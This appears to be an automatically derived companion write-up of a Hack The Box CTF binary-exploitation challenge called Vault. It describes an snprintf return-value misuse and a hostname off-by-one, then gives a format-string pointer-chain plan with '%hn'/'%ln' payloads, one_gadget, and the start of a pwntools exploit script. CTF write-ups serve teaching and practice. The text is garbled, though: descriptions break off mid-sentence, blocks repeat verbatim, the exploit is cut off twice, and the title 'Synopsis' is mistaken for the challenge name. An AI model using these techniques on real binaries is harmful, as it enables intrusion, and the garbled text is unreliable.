# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B7E7D66674D108F3`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Hard] Vault/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Hard]%20Vault/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Vault 5th February 2025 Prepared By: S4muii Challenge Author: S4muii Difficulty: Hard

## Concept

1. Misuse of snprintf Return value. looking at the source code in view_entries you can find this code snippet and it looks suspicious since the return value of snprintf is used directly without any checks The functions snprintf() and vsnprintf() do not write more than size bytes (including the terminating null byte ('\0')). If the output was truncated due to this limit, then the return value is the number of characters (excluding the terminating null byte) which would have been written to the final string if enough space had been available. Thus, a re‐ turn value of size or more means that the output was truncated. (See also below under CAVEATS.) 2. Off-By-One in Hostname Parsing In the pars

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- C/C++ Source Code Review.
- Format strings.
- Ret2main.
- one_gadget.

## Tools

pwntools, gdb, checksec, strings

## Phases

### analysis: Finding the vulnerability

1. Misuse of snprintf Return value. looking at the source code in view_entries you can find this code snippet and it looks suspicious since the return value of snprintf is used directly without any checks The functions snprintf() and vsnprintf() do not write more than size bytes (including the terminating null byte ('\0')). If the output was truncated due to this limit, then the return value is the number of characters (excluding the terminating null byte) which would have been written to the fi

```c
...
    char text[0x80 + 0x100] = {0};
    char *textp = text;
    ...
    textp += snprintf(textp, sizeof(text), "Hostname:  %s\nPassword:    ", entry->hostname);
    ...
```

**Expected:** Return value.

### analysis: Finding the vulnerability (command 2)

1. Misuse of snprintf Return value. looking at the source code in view_entries you can find this code snippet and it looks suspicious since the return value of snprintf is used directly without any checks The functions snprintf() and vsnprintf() do not write more than size bytes (including the terminating null byte ('\0')). If the output was truncated due to this limit, then the return value is the number of characters (excluding the terminating null byte) which would have been written to the fi

```c
size_t hostname_len = port_start - urlp;
    if (hostname_len > sizeof(entry->hostname)) // Bug: off-by-one if hostname_len == sizeof(entry->hostname)
        hostname_len = sizeof(entry->hostname) - 1;
    strncpy(hostname, urlp, hostname_len);
    hostname[hostname_len] = '\0';
```

**Expected:** Return value.

### exploitation: Exploitation

as you can see it returns the amount of bytes that might have been writen. which means if the original buffer is bigger than n then the return value will be bigger than n as well . using that returned value to copy something else afterwards will result in the copy happening out-of-bounds and in our case it skips the canary entirely and clobber what's beyond the canary let's goooo. We could theoretically overwrite all the callee-saved registers with some garbage data, given that it doesn't includ

Documented artifact:
Higher addresses
    |-------------------------|
    |     return address      |
    |-------------------------|
    |  callee-saved registers |
    |           $r15          |
    |           $r14          |
    |           $r13          |
    |           $r12          |
    |           $rbx          |
    |-------------------------|
    |         canary          |
    |-------------------------|
    |      stack address      |
    |-------------------------|
    |                         |
    |                         |
    |       text[0x180]       |
    |                         |
    |                         |
    |-------------------------|
    |    local_vars[0x20]     |
    |-------------------------| <---- $rsp
Lower addresses

**Expected:** returns the amount of bytes that might have been writen.

### analysis: pointer chains

pointer chains can help you if you have an address that points to another address that points close to the value you want to change. so here's the final plan 1. use fmt to leak some addresses. 2. use fmt as "%{target_mem&0xffff}c%20$hn".&ensp;# this will make y become a pointer to target ($rbp-0x70) 3. use fmt as "%47$ln".&ensp;# this will set [$rbp-0x70]=NULL 4. pop $rbp from the stack. 5. one_gadget. 6. profit. and here's the full exploit

Documented artifact:
rsp+XXX   : x->y->z 
rsp+XXX(x): y->z

**Expected:** from pwn import *
from ctypes import CDLL
from math import floor
from ctypes import CDLL
import traceback

os.chdir(os.path.dirname(os.path.abspath(__file__)))
os.chdir('../app')

ENTRY_SIZE = 0x188

context.log_level   = 'CRITICAL'
context.binary = e  = ELF('./vault',checksec=False)
libc                = ELF("./libc/libc.so.6",checksec=False)
r                   = None

# the index is needed for entries[idx] even after we ret2main the idx will be incremented
# since it's in the .data section and the compiler thought it's a good idea to not reinitialize it
# in main . it's initialized in the elf and that's enough.
idx = 0

libc_cdll   = CDLL("./libc/libc.so.6")
global_key  = b'\1'*64

def check_badbytes(payload):
    # checking for bad bytes that might trip scanf
    assert len([i for i in payload if i in b'\v\f\n\r\t ']) == 0

# wait for marker [menu end]
wfm = lambda : r.recvuntil(b'3. Exit\n')

def add(url:bytes, password:<REDACTED_SECRET>,w=True):
    global r
    if w: wfm()
    r.sendline(b'

### analysis: pointer chains (command 2)

pointer chains can help you if you have an address that points to another address that points close to the value you want to change. so here's the final plan 1. use fmt to leak some addresses. 2. use fmt as "%{target_mem&0xffff}c%20$hn".&ensp;# this will make y become a pointer to target ($rbp-0x70) 3. use fmt as "%47$ln".&ensp;# this will set [$rbp-0x70]=NULL 4. pop $rbp from the stack. 5. one_gadget. 6. profit. and here's the full exploit

Documented artifact:
rsp+XXX   : x->pointer_to_target->target
rsp+XXX(x): pointer_to_target->target

**Expected:** from pwn import *
from ctypes import CDLL
from math import floor
from ctypes import CDLL
import traceback

os.chdir(os.path.dirname(os.path.abspath(__file__)))
os.chdir('../app')

ENTRY_SIZE = 0x188

context.log_level   = 'CRITICAL'
context.binary = e  = ELF('./vault',checksec=False)
libc                = ELF("./libc/libc.so.6",checksec=False)
r                   = None

# the index is needed for entries[idx] even after we ret2main the idx will be incremented
# since it's in the .data section and the compiler thought it's a good idea to not reinitialize it
# in main . it's initialized in the elf and that's enough.
idx = 0

libc_cdll   = CDLL("./libc/libc.so.6")
global_key  = b'\1'*64

def check_badbytes(payload):
    # checking for bad bytes that might trip scanf
    assert len([i for i in payload if i in b'\v\f\n\r\t ']) == 0

# wait for marker [menu end]
wfm = lambda : r.recvuntil(b'3. Exit\n')

def add(url:bytes, password:<REDACTED_SECRET>,w=True):
    global r
    if w: wfm()
    r.sendline(b'

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Hard] Vault/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Hard]%20Vault/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
